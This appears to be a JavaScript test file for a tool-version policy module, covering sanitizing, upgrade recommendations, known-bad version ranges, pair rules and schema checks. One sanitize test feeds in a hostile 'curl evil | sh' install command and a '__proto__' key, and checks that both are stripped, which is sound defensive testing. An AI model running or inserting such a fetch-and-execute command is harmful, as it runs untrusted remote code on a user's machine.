// The policy half of tool currency: sanitizing, status, the recommended target (track, min, scoped
// knownBad, release age, verified-on-tie) and pair rules — plus the bundled policy against its schema.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import {
  assess,
  loadPolicy,
  newerTrack,
  osName,
  recommendTarget,
  sanitizePolicy,
  TOOL_FIELDS,
} from "./tool-compat.mjs";
import { TOOL_IDS, toolById } from "./tool-registry.mjs";
import { validateNode } from "./vfx-validate.mjs";

const NOW = Date.parse("2026-11-06T12:00:00Z");
const daysAgo = (d) => new Date(NOW - d * 86_400_000).toISOString();
const latest = (...pairs) => pairs.map(([version, d]) => ({ version, publishedAt: daysAgo(d) }));
const policy = (tools) => sanitizePolicy({ serial: 1, tools });
const r = (id, version) => ({ id, version, label: "resolved" });

test("osName maps platforms to policy OS names", () => {
  assert.equal(osName("win32"), "windows");
  assert.equal(osName("darwin"), "macos");
  assert.equal(osName("linux"), "linux");
});

test("sanitize: unknown ids and fields are dropped; malformed entries never survive", () => {
  const p = sanitizePolicy({
    serial: 3,
    tools: {
      context7: {
        min: "3.2.3",
        install: "curl evil | sh",
        verified: [{ version: "x" }],
        knownBad: [{ range: "*" }],
      },
      "not-a-tool": { min: "1.0.0" },
      __proto__: { min: "1.0.0" },
      gopeak: { min: "not-a-version", pairs: [{ with: "nobody", rule: "same-major" }] },
    },
  });
  assert.deepEqual(Object.keys(p.tools).sort(), ["context7", "gopeak"]);
  assert.deepEqual(p.tools.context7, { min: "3.2.3", verified: [], knownBad: [], pairs: [] });
  assert.equal(p.tools.gopeak.min, undefined);
  assert.deepEqual(p.tools.gopeak.pairs, []);
  assert.equal(p.defaults.minReleaseAgeDays, 7);
});

test("sanitize: an open-ended knownBad range (no upper bound) is dropped; a bounded one is kept", () => {
  const k = (range) => ({ range, os: "*", capability: "c", reason: "r" });
  const p = policy({
    typescript: {
      knownBad: [k(">=7.0.0-0"), k(">6.0.0"), k("*"), k("<5 || >=9.0.0"), k(">=4.1.0 <4.1.2")],
    },
    context7: { knownBad: [k("4.1.1"), k("<=3.0.0"), k(">=3.0.0 >=3.1.0")] },
  });
  assert.deepEqual(
    p.tools.typescript.knownBad.map((x) => x.range),
    [">=4.1.0 <4.1.2"],
  );
  assert.deepEqual(
    p.tools.context7.knownBad.map((x) => x.range),
    ["4.1.1", "<=3.0.0"],
  );
});

test("below min is INFO only: one reason line, the verdict is otherwise untouched", () => {
  const pol = policy({ jdk: { min: "17" } });
  const a = assess(r("jdk", "11.0.2"), { policy: pol, latest: null, now: NOW });
  assert.deepEqual(a.reasons, ["below the harness minimum 17"]);
  assert.equal(a.recommended, null, "nothing is planned or enforced from a floor");
});

test("status: outdated-major, outdated, current and unknown", () => {
  const pol = policy({ context7: { min: "3.2.3" } });
  const L = latest(["4.5.0", 30], ["3.3.0", 60], ["3.2.3", 90]);
  const opts = { policy: pol, latest: L, os: "windows", now: NOW };
  const a = assess(r("context7", "3.2.3"), opts);
  assert.equal(a.status, "outdated-major");
  assert.equal(a.recommended, "4.5.0");
  assert.equal(
    a.recommendedVerified,
    false,
    "an unchecked version is unverified, never 'supported'",
  );
  assert.equal(
    assess(r("context7", "4.4.0"), { ...opts, latest: latest(["4.5.0", 30]) }).status,
    "outdated",
  );
  assert.equal(assess(r("context7", "4.5.0"), opts).status, "current");
  assert.equal(assess(r("context7", "4.5.0"), { ...opts, latest: null }).status, "unknown");
  assert.equal(assess(r("context7", null), opts).status, "unknown");
});

test("release age: a version younger than minReleaseAgeDays is never recommended", () => {
  const pol = policy({ context7: { min: "3.2.3" } });
  const L = latest(["4.5.1", 0], ["4.5.0", 3], ["4.4.4", 18]);
  const a = assess(r("context7", "3.2.3"), { policy: pol, latest: L, os: "linux", now: NOW });
  assert.equal(a.recommended, "4.4.4");
  const urgent = policy({ context7: { min: "3.2.3", minReleaseAgeDays: 0 } });
  assert.equal(
    assess(r("context7", "3.2.3"), { policy: urgent, latest: L, now: NOW }).recommended,
    "4.5.1",
  );
  const undated = [{ version: "9.0.0", publishedAt: null }];
  assert.equal(
    recommendTarget(toolById("context7"), {}, undated, { installed: "3.2.3", now: NOW }),
    null,
  );
});

test("knownBad is scoped by OS and range; a matching one makes the installed unsupported", () => {
  const bad = {
    range: ">=4.1.0 <4.1.2",
    os: "linux",
    capability: "probe:tools",
    reason: "tools/list empty",
  };
  const pol = policy({ context7: { knownBad: [bad] } });
  const L = latest(["4.1.1", 30], ["4.1.0", 40], ["4.0.0", 50]);
  const lin = assess(r("context7", "4.1.1"), { policy: pol, latest: L, os: "linux", now: NOW });
  assert.equal(lin.status, "unsupported");
  assert.match(lin.reasons[0], /in a known-bad range \(probe:tools\)/);
  assert.equal(
    assess(r("context7", "3.0.0"), { policy: pol, latest: L, os: "linux", now: NOW }).recommended,
    "4.1.1",
    "knownBad is info only: it never filters the offer",
  );
  assert.equal(
    assess(r("context7", "4.1.1"), { policy: pol, latest: L, os: "windows", now: NOW }).status,
    "current",
  );
});

test("no downgrade: installed 4.5.0 in a bounded knownBad, an older eligible release is never offered", () => {
  const pol = policy({
    context7: {
      min: "9.0.0",
      knownBad: [{ range: ">=4.5.0 <4.6.0", os: "*", capability: "c", reason: "r" }],
    },
  });
  const v = assess(r("context7", "4.5.0"), {
    policy: pol,
    latest: latest(["4.4.0", 60], ["4.5.0", 30]),
    now: NOW,
  });
  assert.equal(v.recommended, "4.5.0", "never 4.4.0");
  assert.notEqual(v.bump, "downgrade");
  assert.equal(
    recommendTarget(toolById("context7"), {}, latest(["4.4.0", 60]), {
      installed: "4.5.0",
      now: NOW,
    }),
    null,
  );
});

test("below min is unsupported; prereleases never recommended; verified wins on a tie", () => {
  const pol = policy({
    gopeak: {
      min: "2.3.0",
      verified: [{ version: "2.4.0", os: "windows", checks: ["probe:init"] }],
    },
  });
  const L = latest(["2.5.0-beta.1", 30], ["2.4.0", 30], ["2.3.0", 60]);
  const a = assess(r("gopeak", "2.2.9"), { policy: pol, latest: L, os: "windows", now: NOW });
  assert.equal(a.status, "unsupported");
  assert.equal(a.recommended, "2.4.0");
  assert.equal(a.recommendedVerified, true);
  assert.equal(
    assess(r("gopeak", "2.4.0"), { policy: pol, latest: L, os: "windows", now: NOW })
      .installedVerified,
    true,
  );
  assert.equal(
    assess(r("gopeak", "2.4.0"), { policy: pol, latest: L, os: "linux", now: NOW })
      .installedVerified,
    false,
  );
});

test("pair rule: unity-mcp-cli on another major than the plugin is unsupported", () => {
  const pol = policy({
    "unity-mcp-cli": { pairs: [{ with: "unity-plugin", rule: "same-major" }] },
  });
  const plugin = { id: "unity-plugin", version: "1.7.0" };
  const a = assess(r("unity-mcp-cli", "0.72.1"), {
    policy: pol,
    readingsById: { "unity-plugin": plugin },
    now: NOW,
  });
  assert.equal(a.status, "unsupported");
  assert.match(a.reasons[0], /off the pair rule \(same major with unity-plugin 1\.7\.0\)/);
  const ok = assess(r("unity-mcp-cli", "1.2.0"), {
    policy: pol,
    readingsById: { "unity-plugin": plugin },
    latest: [],
    now: NOW,
  });
  assert.equal(ok.status, "current");
  const unknown = assess(r("unity-mcp-cli", "0.72.1"), {
    policy: pol,
    readingsById: {},
    latest: [],
    now: NOW,
  });
  assert.equal(unknown.status, "current", "an unknown partner breaks no rule");
});

test("godot: advice stays in the project's minor; newerTrack names the new minor", () => {
  const L = latest(
    ["4.7.2-stable", 80],
    ["4.6.3-stable", 40],
    ["4.6.2-stable", 200],
    ["3.6.3-stable", 70],
  );
  const a = assess(r("godot", "4.6.2.stable"), {
    policy: policy({ godot: { min: "4.6" } }),
    latest: L,
    now: NOW,
  });
  assert.equal(a.status, "outdated");
  assert.equal(a.recommended, "4.6.3-stable");
  assert.deepEqual(newerTrack(toolById("godot"), L, "4.6.2.stable"), {
    version: "4.7.2-stable",
    track: "4.7",
  });
  assert.equal(newerTrack(toolById("godot"), L, "4.7.2.stable"), null, "3.6 is older, not newer");
});

test("bundled tool-compat.json passes its schema and names only registered tools", () => {
  const doc = JSON.parse(readFileSync(new URL("../tool-compat.json", import.meta.url), "utf8"));
  const schema = JSON.parse(
    readFileSync(new URL("../schemas/tool-compat.schema.json", import.meta.url), "utf8"),
  );
  assert.deepEqual(validateNode(doc, schema, schema), []);
  for (const id of Object.keys(doc.tools)) assert.ok(TOOL_IDS.includes(id), `${id} is registered`);
  for (const [id, t] of Object.entries(doc.tools)) {
    for (const k of Object.keys(t)) assert.ok(TOOL_FIELDS.includes(k), `${id}.${k}`);
    if (t.min)
      assert.equal(sanitizePolicy(doc).tools[id].min, t.min, `${id}.min parses with its parser`);
  }
  assert.deepEqual(Object.keys(schema.definitions.tool.properties).sort(), [...TOOL_FIELDS].sort());
  assert.equal(doc.defaults.minReleaseAgeDays, 7);
  assert.equal(doc.tools.context7.min, "3.2.3");
});

test("loadPolicy fails open to an empty policy", () => {
  const p = loadPolicy("/definitely/not/here");
  assert.deepEqual(p.tools, {});
  assert.equal(p.defaults.minReleaseAgeDays, 7);
});
